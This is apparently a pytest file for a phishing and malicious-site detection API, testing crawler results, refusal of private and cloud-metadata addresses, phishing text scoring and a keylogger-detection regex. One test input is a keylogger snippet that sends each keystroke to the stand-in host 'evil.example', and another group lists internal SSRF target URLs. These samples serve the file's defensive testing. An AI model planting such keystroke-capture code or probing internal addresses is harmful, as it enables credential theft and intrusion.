"""Endpoint tests. The database is stubbed and nothing touches the network."""
import pytest
from fastapi.testclient import TestClient

from app.api.v1 import analyze, crawl
from app.core.rate_limiter import limiter
from app.crawler import agent as agent_module
from app.dependencies import get_db
from app.main import app

RISKY = "http://paypal-verify.tk/login"


@pytest.fixture
def client(monkeypatch):
    async def nothing(*args, **kwargs):
        return None

    async def no_db():
        yield None

    for module, name in [(analyze, "log_detection"), (crawl, "log_detection"), (crawl, "save_crawl_report")]:
        monkeypatch.setattr(module, name, nothing)
    monkeypatch.setattr(analyze.virustotal_client, "check_url", nothing)
    monkeypatch.setattr(analyze.whois_client, "get_domain_age_days", nothing)
    monkeypatch.setattr(limiter, "enabled", False)
    app.dependency_overrides[get_db] = no_db
    yield TestClient(app)
    app.dependency_overrides.clear()


def test_crawl_returns_what_the_crawler_found(client, monkeypatch):
    async def fake_crawl(self, url, timeout_s=10):
        return agent_module.CrawlResult(
            url=url, threat_score=65.0,
            js_threats=agent_module.JSThreats(crypto_miner=True),
            threats_found=["Crypto miner detected"],
        )

    monkeypatch.setattr(agent_module.CrawlerAgent, "crawl", fake_crawl)
    monkeypatch.setattr(crawl, "is_public_url", lambda url: True, raising=False)
    data = client.post("/api/v1/crawl/site", json={"url": RISKY}).json()
    assert data["threats_found"] == ["Crypto miner detected"]
    assert data["js_threats"]["crypto_miner"] is True
    assert data["threat_score"] == 65.0


@pytest.mark.parametrize("url", [
    "http://127.0.0.1:9000/login/verify",
    "http://169.254.169.254/login/verify",
    "http://[::1]/login/verify",
    "http://localhost:6379/login/verify",
])
def test_crawl_refuses_private_addresses(client, monkeypatch, url):
    async def must_not_run(self, url, timeout_s=10):
        raise AssertionError("crawler was called")

    monkeypatch.setattr(agent_module.CrawlerAgent, "crawl", must_not_run)
    monkeypatch.setattr("app.ml.url_classifier.URLClassifier.predict",
                        lambda self, u: type("P", (), {"score": 90.0})())
    data = client.post("/api/v1/crawl/site", json={"url": url}).json()
    assert data["threats_found"] == ["URL points to a private or unresolvable address, not crawled"]


def test_url_query_is_not_html_escaped(client):
    url = "https://example.com/a?x=1&y=2"
    assert client.post("/api/v1/analyze/url", json={"url": url}).json()["url"] == url


def test_ordinary_words_do_not_match_short_keywords():
    # "irs" is in "first", "pin" in "shipping", "bank" in "bankrupt"
    assert analyze._heuristic_email_score("First shipping update", "The first parcel is shipping today") == 0
    assert analyze._heuristic_text_score("Our first group photo from the cupid play") == 0


def test_real_phishing_text_still_scores_high():
    score = analyze._heuristic_email_score(
        "URGENT: account suspended",
        "Your account is suspended. PayPal security team: click here immediately and "
        "verify your password, PIN and OTP.",
    )
    assert score >= 70


@pytest.mark.parametrize("script, expected", [
    ("fetch('/api/items').then(show)", False),
    ("addEventListener('keydown', e => fetch('//evil.example/k?' + e.key))", True),
    ("addEventListener('keyup', e => { const x = new XMLHttpRequest() })", True),
    ("addEventListener('keydown', closeMenu)", False),
])
def test_keylogger_pattern(script, expected):
    import re
    source = open(agent_module.__file__, encoding="utf-8").read()
    pattern = re.search(r"if \(/(addEventListener.*?)/is\.test", source).group(1)
    assert bool(re.search(pattern, script, re.I | re.S)) is expected


def test_plural_keywords_match():
    assert analyze._heuristic_email_score("", "send us your passwords") >= 10


def test_link_in_html_email_is_found(client):
    body = '<p>Hello</p><a href="http://paypal-verify.tk/login?a=1&amp;b=2">Open</a>'
    data = client.post("/api/v1/analyze/email", json={"subject": "Hi", "body": body}).json()
    assert data["extracted_urls"] == ["http://paypal-verify.tk/login?a=1&b=2"]


def test_missing_text_is_handled(client):
    assert client.post("/api/v1/analyze/text", json={"text": None}).json()["verdict"] == "UNKNOWN"
